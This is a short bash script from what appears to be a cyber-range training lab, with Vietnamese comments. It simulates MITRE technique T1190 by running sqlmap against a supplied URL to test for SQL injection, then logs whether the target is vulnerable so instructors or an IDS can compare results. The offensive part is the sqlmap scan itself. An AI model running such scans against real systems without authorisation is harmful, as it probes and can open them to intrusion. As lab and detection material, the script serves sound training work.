#!/bin/bash
# D16 — T1190 Exploit Public-Facing Application, payload thật bằng sqlmap.
#   --url http://host/products?id=2 [--level 1] [--risk 1]
# sqlmap đã có sẵn trong image cyberrange/attacker (không cần Metasploit).
# Script chỉ quét trong sandbox, --batch (không hỏi), --timeout giới hạn mỗi
# request; kết thúc exit 0 khi quét xong (dù có hay không có lỗ hổng) để
# AttackRun phân biệt "chạy xong" với "lỗi thực thi". Kết quả "is vulnerable"
# hay "not vulnerable" nằm trong output để giảng viên / IDS đối chiếu.
# Giới hạn D16: Metasploit đầy đủ cần image riêng ~1.5GB, vượt ngân sách RAM
# 16GB của máy lab nên KHÔNG đưa vào image mặc định (xem images/attacker/Dockerfile).
source "$(dirname "$0")/_lib.sh"; parse_args "$@"; require ARG_url
log "sqlmap level=${ARG_level:-1} risk=${ARG_risk:-1} url=$ARG_url"
sqlmap -u "$ARG_url" --batch --level "${ARG_level:-1}" --risk "${ARG_risk:-1}" \
  --timeout 10 --retries 1 --threads 1 --disable-coloring 2>&1 | tee /tmp/sqlmap.out
code=${PIPESTATUS[0]}
if grep -qi "is vulnerable\|injectable" /tmp/sqlmap.out; then
  log "KET LUAN: vulnerable (xem chi tiet trong output tren)"
else
  log "KET LUAN: not vulnerable / khong xac dinh duoc"
fi
exit "$code"
